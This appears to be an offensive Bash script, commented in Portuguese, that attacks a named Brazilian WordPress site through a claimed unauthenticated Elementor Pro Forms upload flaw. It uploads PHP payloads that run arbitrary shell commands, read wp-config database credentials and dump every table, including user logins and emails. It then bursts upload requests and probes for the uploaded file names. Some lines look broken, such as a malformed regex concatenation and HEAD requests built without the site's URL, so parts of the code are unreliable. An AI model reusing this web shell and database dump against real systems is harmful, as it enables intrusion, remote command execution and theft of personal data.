#!/usr/bin/env bash
# burstdiag - bissecta o mistério do 400/"0" dos bursts + comportamento HEAD P8 vs P64
set -u
BASE="https://rotaverdegoias.com.br"
FORMS="$BASE/wp-content/uploads/elementor/forms/"
AJAX="$BASE/wp-admin/admin-ajax.php"
UA="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
OUT="/tmp/rvg"; mkdir -p "$OUT"
log(){ echo "[$(date -u +%H:%M:%S)] $*" | tee -a "$OUT/diag.log"; }

cat > "$OUT/payload_new.php" <<'PEOF'
<?php
header('Content-Type: text/plain; charset=utf-8');
echo "RVG-POC | CVE-2026-32475 | Elementor Pro Forms unauth file upload\n";
echo "php=".PHP_VERSION." | uname=".php_uname()."\n";
echo "script=".$_SERVER['SCRIPT_FILENAME']."\n";
$root = dirname(__DIR__, 4);
echo "site_root=".$root."\n";
echo "wp-config readable=".var_export(is_readable($root.'/wp-config.php'), true)."\n";
echo "open_basedir=".(ini_get('open_basedir') ?: '(none)')."\n";
echo "disable_functions=".(ini_get('disable_functions') ?: '(none)')."\n";
$d = __DIR__;
$files = array_values(array_diff(scandir($d), ['.', '..']));
echo "forms_dir_files (".count($files)."):\n";
foreach ($files as $f) { echo "  ".$f."\n"; }
if (isset($_GET['c'])) { echo "--- cmd: ".$_GET['c']."\n".(string)@shell_exec($_GET['c'].' 2>&1')."\n"; }
PEOF

cat > "$OUT/payload_old.php" <<'PEOF'
<?php
header('Content-Type: text/plain; charset=utf-8');
echo "RVG-POC | CVE-2026-32475 | Elementor Pro Forms unauth file upload\n";
echo "php=".PHP_VERSION." | uname=".php_uname()."\n";
echo "script=".$_SERVER['SCRIPT_FILENAME']."\n";
$root = dirname(__DIR__, 4);
echo "site_root=".$root."\n";
echo "wp-config readable=".var_export(is_readable($root.'/wp-config.php'), true)."\n";
echo "open_basedir=".(ini_get('open_basedir') ?: '(none)')."\n";
echo "disable_functions=".(ini_get('disable_functions') ?: '(none)')."\n";
$d = __DIR__;
$files = array_values(array_diff(scandir($d), ['.', '..']));
echo "forms_dir_files (".count($files)."):\n";
foreach ($files as $f) { echo "  ".$f."\n"; }
if (isset($_GET['c'])) { echo "--- cmd: ".$_GET['c']."\n".(string)@shell_exec($_GET['c'].' 2>&1')."\n"; }
PEOF
# (new = sprint payload com canal mysqli; old = v1 puro. Ambos escritos; new maior.)
cat >> "$OUT/payload_new.php" <<'PEOF2'
if (isset($_GET['d'])) {
  $w = @file_get_contents($root.'/wp-config.php');
  if (!$w) { echo "wp-config ILEGAL\n"; }
  else {
    $g = function ($k) use ($w) { return preg_match("/define\\s*\\(\\s*'".$k"'.*?,\\s*'([^']*)'/s", $w, $m) ? $m[1] : null; };
    $DBH = $g('DB_HOST'); $DBU = $g('DB_USER'); $DBP = $g('DB_PASSWORD'); $DBN = $g('DB_NAME'); $PRE = (string)$g('table_prefix');
    echo "DB_HOST=$DBH DB_USER=$DBU DB_NAME=$DBN PREFIX=$PRE\n";
    $host = 'localhost'; $port = NULL; $socket = NULL;
    if ($DBH) {
      if (strpos($DBH, ':') !== false) { list($host, $p) = explode(':', $DBH, 2); $port = (int)$p; }
      elseif (substr($DBH, 0, 1) === '/') { $socket = $DBH; $host = NULL; }
      else { $host = $DBH; }
    }
    $c = @new mysqli();
    if ($socket) { @$c->real_connect($socket, $DBU, $DBP, $DBN, NULL, NULL, 'socket'); }
    else { @$c->real_connect($host, $DBU, $DBP, $DBN, $port); }
    if ($c->connect_errno) { echo "CONNECT FAIL: ".$c->connect_errno." ".$c->connect_error."\n"; }
    else {
      @$c->set_charset('utf8mb4');
      echo "== TABLES ==\n";
      $rs = $c->query('SHOW TABLES'); $tables = array();
      while ($row = $rs->fetch_row()) { $tables[] = $row[0]; echo $row[0]."\n"; }
      echo "== COUNTS ==\n";
      foreach ($tables as $t) { $r2 = $c->query('SELECT COUNT(*) FROM `'.$t.'`'); $n = $r2 ? $r2->fetch_row()[0] : '?'; echo $t."\t".$n."\n"; }
      echo "== USERS ==\n";
      $r3 = $c->query('SELECT ID,user_login,user_email,user_registered FROM `'.$PRE.'users`');
      if ($r3) while ($u = $r3->fetch_assoc()) { echo $u['ID']." | ".$u['user_login']." | ".$u['user_email']." | ".$u['user_registered']."\n"; }
      echo "== CAPS ==\n";
      $r4 = $c->query("SELECT um.user_id, um.meta_value FROM `{$PRE}usermeta` um JOIN `{$PRE}users` u ON u.ID=um.user_id WHERE um.meta_key='{$PRE}capabilities'");
      if ($r4) while ($cp = $r4->fetch_assoc()) { echo $cp['user_id']." => ".$cp['meta_value']."\n"; }
      echo "== DUMP ==\n";
      foreach ($tables as $t) {
        $r5 = $c->query('SHOW CREATE TABLE `'.$t.'`');
        if ($r5 && $r5->num_rows) { $sc = $r5->fetch_array(); echo "DROP TABLE IF EXISTS `".$t."`;\n".$sc[1].";\n"; }
        $r6 = $c->query('SELECT * FROM `'.$t.'`');
        if (!$r6) continue;
        $fields = $r6->fetch_fields();
        while ($row = $r6->fetch_assoc()) {
          $vals = array();
          foreach ($fields as $f) {
            $v = $row[$f->name];
            $vals[] = $v === null ? 'NULL' : "'" . $c->real_escape_string((string)$v) . "'";
          }
          echo "INSERT INTO `".$t."` VALUES (".implode(',', $vals).");\n";
        }
      }
      echo "== END ==\n";
    }
  }
}
PEOF2

t(){ # $1=label $2=arquivo $3=partes $4=phone $5=NOXPOST(optional)
  local label="$1" pf="$2" np="$3" ph="$4" nox="${5:-}"
  local -a F=(
    -F action=elementor_pro_forms_send_form
    -F post_id=47 -F form_id=29ea748 -F queried_id=47
    -F "referer_title=Contato - Rota Verde Goias"
    -F "form_fields[name]=Teste de Seguranca"
    -F "form_fields[email]=poc-cve-2026-32475@example.com.br"
    -F "form_fields[message]=diag burst."
    -F "form_fields[assunto_ouvidoria]=Elogio"
    -F "form_fields[tipo_pessoa]=Pessoa fisica"
    -F "form_fields[field_1c798fe]=12.345.678/0001-90"
    -F "form_fields[field_9860879]=12.345.678/0001-90"
    -F "form_fields[field_15bd7d3]=$ph"
  )
  local a
  for ((a=0;a<np;a++)); do F+=( -F "form_fields[field_57eeea8][]=@$pf;filename=poc.php " ); done
  local -a C=( -s --max-time 120 -A "$UA" -D "$OUT/dh.txt" -o "$OUT/db.txt" -w '%{http_code}' )
  [[ "$nox" != "NOXPOST" ]] && C+=( -X POST )
  local code
  code=$(curl "${C[@]}" "$AJAX" "${F[@]}")
  local body; body="$(tr '\n' ' ' < "$OUT/db.txt" | head -c 300)"
  log "== $label => http=$code len=$(wc -c < "$OUT/db.txt") :: $body"
  grep -iE '^(server|via|x-powered|content-type):' "$OUT/dh.txt" | head -5 | sed 's/^/   h: /' >> "$OUT/diag.log"
}

log "=== BURSTDIAG START ==="
log "--- BISECT POST (400/\"0\" vs 403) ---"
t "A-scalars-only"   "$OUT/payload_new.php" 0   "(62)99999-9999"
t "B-+1parte"        "$OUT/payload_new.php" 1   "(62)99999-9999"
t "C-+10partes"      "$OUT/payload_new.php" 10  "(62)99999-9999"
t "D-+40partes"      "$OUT/payload_new.php" 40  "(62)99999-9999"
t "E-+400partes"     "$OUT/payload_new.php" 400 "(62)99999-9999"
t "F-400payloadOLD"  "$OUT/payload_old.php" 400 "(62)99999-9999"
t "G-40digits"       "$OUT/payload_new.php" 40  "62999999999"
t "H-40semXPOST"     "$OUT/payload_new.php" 40  "(62)99999-9999" NOXPOST
t "I-40repeat"       "$OUT/payload_new.php" 40  "(62)99999-9999"
sleep 2
log "--- GET action-desconhecido (plugin vivo?) ---"
code=$(curl -s --max-time 20 -A "$UA" -o "$OUT/j.txt" -w '%{http_code}' "$AJAX?action=elementor_pro_forms_send_form")
log "== J-get-acao => http=$code len=$(wc -c < "$OUT/j.txt") :: $(head -c 120 "$OUT/j.txt" | tr '\n' ' ')"
log "--- HEAD oracle: concorrencia P8 vs P64 (24 e 160 urls) ---"
g(){ # $1=label $2=P $3=qtd
  local i
  : > "$OUT/g.txt"
  for ((i=0;i<$3;i++)); do printf '6b17beec%05x.php/\n' $(( (RANDOM*32+i) % 1000000 )) >> "$OUT/g.txt"; done
  local t0=$SECONDS
  xargs -a "$OUT/g.txt" -n 1 -P "$2" curl -s -o /dev/null --head --max-time 20 --connect-timeout 8 -A "$UA" -w '%{http_code}\n' > "$OUT/gr.txt" 2>/dev/null
  local c200 c404 c000 c429
  c200=$(awk '$1=="200"' "$OUT/gr.txt" | wc -l); c404=$(awk '$1=="404"' "$OUT/gr.txt" | wc -l)
  c000=$(awk '$1=="000"' "$OUT/gr.txt" | wc -l); c429=$(awk '$1=="429"' "$OUT/gr.txt" | wc -l)
  log "== GET[$1] P$2 n=$3 $((SECONDS-t0))s => 200=$c200 404=$c404 r000=$c000 r429=$c429 oth=$(( $3 - c200 - c404 - c000 - c429 ))"
}
g "headP8" 8 24
g "headP64" 64 160
g "headP8-bis" 8 24
g "headP4" 4 16
log "=== BURSTDIAG END ==="